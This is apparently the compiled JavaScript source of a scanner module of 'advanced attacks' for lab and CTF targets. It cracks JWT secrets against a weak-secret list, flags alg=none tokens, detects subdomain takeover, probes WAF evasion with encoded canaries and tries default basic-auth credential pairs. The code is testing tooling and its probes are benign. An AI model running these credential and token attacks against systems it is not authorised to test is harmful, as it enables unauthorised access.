"use strict";
// ---------------------------------------------------------------------------
// Advanced offensive mechanisms — JWT forge/crack, subdomain takeover,
// WAF-evasion fuzzing, default-credential basic-auth strikes.
//
// Runs through the shared CheckSpec engine. JWT cracking and takeover probes
// are read-only; the basic-auth strike is mutating and self-gates on an
// authorised run (engine skips it otherwise). Lab/CTF use on owned targets.
// ---------------------------------------------------------------------------
var __createBinding = (this && this.__createBinding) || (Object.create ? (function(o, m, k, k2) {
    if (k2 === undefined) k2 = k;
    var desc = Object.getOwnPropertyDescriptor(m, k);
    if (!desc || ("get" in desc ? !m.__esModule : desc.writable || desc.configurable)) {
      desc = { enumerable: true, get: function() { return m[k]; } };
    }
    Object.defineProperty(o, k2, desc);
}) : (function(o, m, k, k2) {
    if (k2 === undefined) k2 = k;
    o[k2] = m[k];
}));
var __setModuleDefault = (this && this.__setModuleDefault) || (Object.create ? (function(o, v) {
    Object.defineProperty(o, "default", { enumerable: true, value: v });
}) : function(o, v) {
    o["default"] = v;
});
var __importStar = (this && this.__importStar) || (function () {
    var ownKeys = function(o) {
        ownKeys = Object.getOwnPropertyNames || function (o) {
            var ar = [];
            for (var k in o) if (Object.prototype.hasOwnProperty.call(o, k)) ar[ar.length] = k;
            return ar;
        };
        return ownKeys(o);
    };
    return function (mod) {
        if (mod && mod.__esModule) return mod;
        var result = {};
        if (mod != null) for (var k = ownKeys(mod), i = 0; i < k.length; i++) if (k[i] !== "default") __createBinding(result, mod, k[i]);
        __setModuleDefault(result, mod);
        return result;
    };
})();
Object.defineProperty(exports, "__esModule", { value: true });
exports.ATTACK_CHECKS = void 0;
exports.runAttacks = runAttacks;
const node_crypto_1 = require("node:crypto");
const engine = __importStar(require("./engine"));
async function defaultFetch(url, init = {}) {
    // eslint-disable-next-line @typescript-eslint/no-var-requires
    const { proxyFetch } = require("./net");
    const ctl = new AbortController();
    const t = setTimeout(() => ctl.abort(), 8000);
    try {
        const res = await proxyFetch(url, { ...init, signal: ctl.signal, redirect: "manual" });
        const headers = {};
        res.headers.forEach((v, k) => { headers[k.toLowerCase()] = v; });
        return { status: res.status, headers, body: (await res.text().catch(() => "")).slice(0, 200_000) };
    }
    catch {
        return { status: 0, headers: {}, body: "" };
    }
    finally {
        clearTimeout(t);
    }
}
function fetcherOf(ctx) {
    return ctx.fetchLike ?? defaultFetch;
}
// ---------------------------------------------------------------------------
// 1. JWT attacks — alg=none forgery + weak-HS256 secret cracking
// ---------------------------------------------------------------------------
const JWT_RE = /eyJ[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]*/g;
const WEAK_SECRETS = ["secret", "password", "123456", "lab", "key", "jwt", "admin", "changeme", "test", "hs256", "labscan", "lab-secret", "supersecret"];
function b64urlJson(part) {
    try {
        return JSON.parse(Buffer.from(part, "base64url").toString("utf8"));
    }
    catch {
        return null;
    }
}
function signHs(token, secret) {
    const [h, p] = token.split(".");
    const sig = (0, node_crypto_1.createHmac)("sha256", secret).update(`${h}.${p}`).digest("base64url");
    return `${h}.${p}.${sig}`;
}
const jwtAttack = {
    id: "attack.jwt.forge", category: "Advanced attacks", title: "JWT forge / weak secret",
    async run(ctx) {
        const title = "JWT forge / weak secret";
        const f = fetcherOf(ctx);
        const pages = [];
        const home = await f(ctx.baseUrl);
        pages.push(home.body);
        const bundles = (home.body.match(/src="([^"]+\.js[^"]*)"/gi) ?? []).slice(0, 3).map((m) => m.replace(/^src="/i, "").replace(/"$/, ""));
        for (const b of bundles) {
            const u = b.startsWith("http") ? b : `${ctx.baseUrl}${b.startsWith("/") ? "" : "/"}${b}`;
            pages.push((await f(u)).body);
        }
        const tokens = Array.from(new Set(pages.join("\n").match(JWT_RE) ?? [])).slice(0, 5);
        if (!tokens.length)
            return [{ sev: "INFO", title, detail: "no JWTs present in page or scripts (3 bundles max)" }];
        const out = [];
        for (const tok of tokens) {
            const [h] = tok.split(".");
            const header = b64urlJson(h);
            const alg = String(header?.alg ?? "?");
            // alg=none forgery (strip signature)
            if (/none/i.test(alg)) {
                const forged = `${tok.split(".").slice(0, 2).join(".")}.`;
                out.push({ sev: "FAIL", title, detail: `token declares alg=none — trivially forgeable (forged copy built: ${forged.slice(0, 24)}…)` });
                continue;
            }
            // weak HMAC secret
            if (/^HS(256|384|512)$/.test(alg)) {
                let cracked = null;
                for (const sec of WEAK_SECRETS) {
                    const signed = signHs(tok, sec);
                    const a = Buffer.from(signed.split(".")[2]);
                    const b = Buffer.from(tok.split(".")[2] ?? "");
                    if (a.length === b.length && a.length > 0 && (0, node_crypto_1.timingSafeEqual)(a, b)) {
                        cracked = sec;
                        break;
                    }
                }
                if (cracked) {
                    out.push({ sev: "FAIL", title, detail: `${alg} token signed with weak secret "${cracked}" — any identity can be forged` });
                    continue;
                }
                out.push({ sev: "WARN", title, detail: `${alg} token present — secret not in the ${WEAK_SECRETS.length}-word lab list; verify expiry/audience claims manually` });
                continue;
            }
            out.push({ sev: "INFO", title, detail: `token uses ${alg} — not forgeable with the lab toolset` });
        }
        return out;
    },
};
// ---------------------------------------------------------------------------
// 2. Subdomain takeover — dangling CNAME to claimable services
// ---------------------------------------------------------------------------
const TAKEOVER_PATTERNS = [
    { re: /\.github\.io$/i, svc: "GitHub Pages", sig: /There isn't a GitHub Pages site here|For root URLs/i },
    { re: /\.herokuapp\.com$/i, svc: "Heroku", sig: /no-such-app|No such app|herokucdn\.com\/error-pages/i },
    { re: /\.s3[.-][a-z0-9-]*\.amazonaws\.com$/i, svc: "AWS S3", sig: /NoSuchBucket|The specified bucket does not exist/i },
    { re: /\.cloudfront\.net$/i, svc: "CloudFront", sig: /Bad request|ERROR: The request could not be satisfied/i },
    { re: /\.azurewebsites\.net$/i, svc: "Azure Web Apps", sig: /404 Web Site not found|Error 404/i },
    { re: /\.trafficmanager\.net$/i, svc: "Azure Traffic Manager", sig: /not found|does not exist/i },
    { re: /\.fastly\.net$/i, svc: "Fastly", sig: /Fastly error|unknown domain/i },
    { re: /\.shopify\.com$/i, svc: "Shopify", sig: /Only one step left|Sorry, this shop is currently unavailable/i },
    { re: /\.pantheon\.io$/i, svc: "Pantheon", sig: /404 error unknown site|Unknown site/i },
    { re: /\.ghost\.io$/i, svc: "Ghost", sig: /The thing you were looking for is no longer here/i },
    { re: /\.readme\.io$/i, svc: "Readme", sig: /Project doesnt exist|doesn't exist/i },
    { re: /\.webflow\.io$/i, svc: "Webflow", sig: /The page you are looking for doesn't exist|404/i },
];
const takeover = {
    id: "attack.dns.takeover", category: "Advanced attacks", title: "Subdomain takeover",
    async run(ctx) {
        const title = "Subdomain takeover";
        const cname = (ctx.cname ?? "").toLowerCase().replace(/\.$/, "");
        if (!cname)
            return [{ sev: "PASS", title, detail: "no dangling CNAME — nothing to claim" }];
        const hit = TAKEOVER_PATTERNS.find((p) => p.re.test(cname));
        if (!hit)
            return [{ sev: "PASS", title, detail: `CNAME ${cname} points to a service without a known claimable pattern` }];
        const f = fetcherOf(ctx);
        const r = await f(`https://${ctx.host}`);
        if (r.status === 0)
            return [{ sev: "WARN", title, detail: `CNAME points at ${hit.svc} (${cname}) — HTTPS fetch failed, verify claimability manually` }];
        if (hit.sig.test(r.body) || r.status === 404) {
            return [{ sev: "FAIL", title, detail: `dangling CNAME → ${hit.svc} (${cname}) answers with the unclaimed-site signature — the subdomain can be registered and serve attacker content` }];
        }
        return [{ sev: "PASS", title, detail: `${hit.svc} CNAME answers with real content — claimed, not takeable` }];
    },
};
// ---------------------------------------------------------------------------
// 3. WAF-evasion fuzzing — encoded variants against reflected parameters
// ---------------------------------------------------------------------------
const EVASION_PROBES = [
    { name: "plain", payload: "<labscan-evasion>", canary: "<labscan-evasion>" },
    { name: "case-mixing", payload: "<LABSCAN-EVASION>", canary: "<labscan-evasion>" },
    { name: "url-encoded", payload: "%3Clabscan-evasion%3E", canary: "<labscan-evasion>" },
    { name: "double-url-encoded", payload: "%253Clabscan-evasion%253E", canary: "<labscan-evasion>" },
    { name: "js-unicode", payload: "\\u003clabscan-evasion\\u003e", canary: "<labscan-evasion>" },
];
const wafEvasion = {
    id: "attack.waf.evasion", category: "Advanced attacks", title: "WAF / filter evasion",
    async run(ctx) {
        const title = "WAF / filter evasion";
        const f = fetcherOf(ctx);
        const out = [];
        const params = ["q", "s", "search", "name", "input"];
        let blocked = 0;
        let bypass = null;
        let bypassParam = "";
        for (const p of params) {
            const statuses = {};
            const reflected = {};
            for (const v of EVASION_PROBES) {
                const r = await f(`${ctx.baseUrl}/?${p}=${encodeURIComponent(v.payload)}`);
                statuses[v.name] = r.status;
                reflected[v.name] = r.body.includes(v.canary) || r.body.includes(v.payload);
                if (r.status === 403 || r.status === 406 || /web application firewall|request blocked|access denied/i.test(r.body.slice(0, 2000))) {
                    if (v.name === "plain")
                        blocked++;
                    else if (!bypass && reflected[v.name]) {
                        bypass = v.name;
                        bypassParam = p;
                    }
                }
            }
            // plain blocked but an encoded variant reflected = bypass
            const plainBlocked = statuses.plain === 403 || statuses.plain === 406;
            if (plainBlocked && !bypass) {
                const alt = EVASION_PROBES.find((v) => v.name !== "plain" && reflected[v.name]);
                if (alt) {
                    bypass = alt.name;
                    bypassParam = p;
                }
            }
        }
        if (bypass) {
            out.push({ sev: "FAIL", title, detail: `filter bypassed: parameter "${bypassParam}" blocks the plain probe but reflects the ${bypass} variant — attacker payloads reach the app through encoding` });
        }
        if (blocked && !bypass) {
            out.push({ sev: "PASS", title, detail: `WAF/filter present and held — ${blocked} probe variant(s) blocked, none bypassed` });
        }
        if (!blocked) {
            out.push({ sev: "INFO", title, detail: "no WAF signature detected (5 encoding variants x 5 parameter shapes, all answered)" });
        }
        return out;
    },
};
// ---------------------------------------------------------------------------
// 4. Default-credential basic-auth strike (mutating — authorised runs only)
// ---------------------------------------------------------------------------
const BASIC_PAIRS = [
    ["admin", "admin"], ["admin", "password"], ["admin", "123456"], ["root", "root"],
    ["root", "toor"], ["test", "test"], ["lab", "lab"], ["guest", "guest"],
];
const basicDefaults = {
    id: "attack.auth.basic-defaults", category: "Advanced attacks", title: "Default basic-auth credentials", mutating: true,
    async run(ctx) {
        const title = "Default basic-auth credentials";
        const f = fetcherOf(ctx);
        const paths = ["/", "/admin", "/manager/html", "/jenkins", "/phpmyadmin", "/server-status"];
        const out = [];
        let challenged = 0;
        for (const p of paths) {
            const probe = await f(ctx.baseUrl + p);
            const www = probe.headers["www-authenticate"] ?? "";
            if (probe.status !== 401 || !/basic/i.test(www))
                continue;
            challenged++;
            for (const [u, pw] of BASIC_PAIRS) {
                const cred = Buffer.from(`${u}:${pw}`).toString("base64");
                const r = await f(ctx.baseUrl + p, { headers: { authorization: `Basic ${cred}` } });
                if (r.status >= 200 && r.status < 400) {
                    return [{ sev: "FAIL", title, detail: `${p} accepts default basic-auth pair ${u}:${pw} — instant entry` }];
                }
            }
        }
        if (challenged)
            out.push({ sev: "PASS", title, detail: `${challenged} basic-auth challenge(s) present — all ${BASIC_PAIRS.length * challenged} default pair attempts refused` });
        else
            out.push({ sev: "INFO", title, detail: "no HTTP basic-auth challenge on the 6 probed paths" });
        return out;
    },
};
exports.ATTACK_CHECKS = [jwtAttack, takeover, wafEvasion, basicDefaults];
/** Run the advanced attack suite through the engine. */
async function runAttacks(ctx, opts = {}) {
    const outcome = await engine.runChecks(exports.ATTACK_CHECKS, ctx, {
        authorised: ctx.authorised,
        concurrency: 2,
        engineName: "attacks",
    });
    if (opts.onResult)
        for (const r of outcome.results)
            opts.onResult(r);
    return outcome;
}
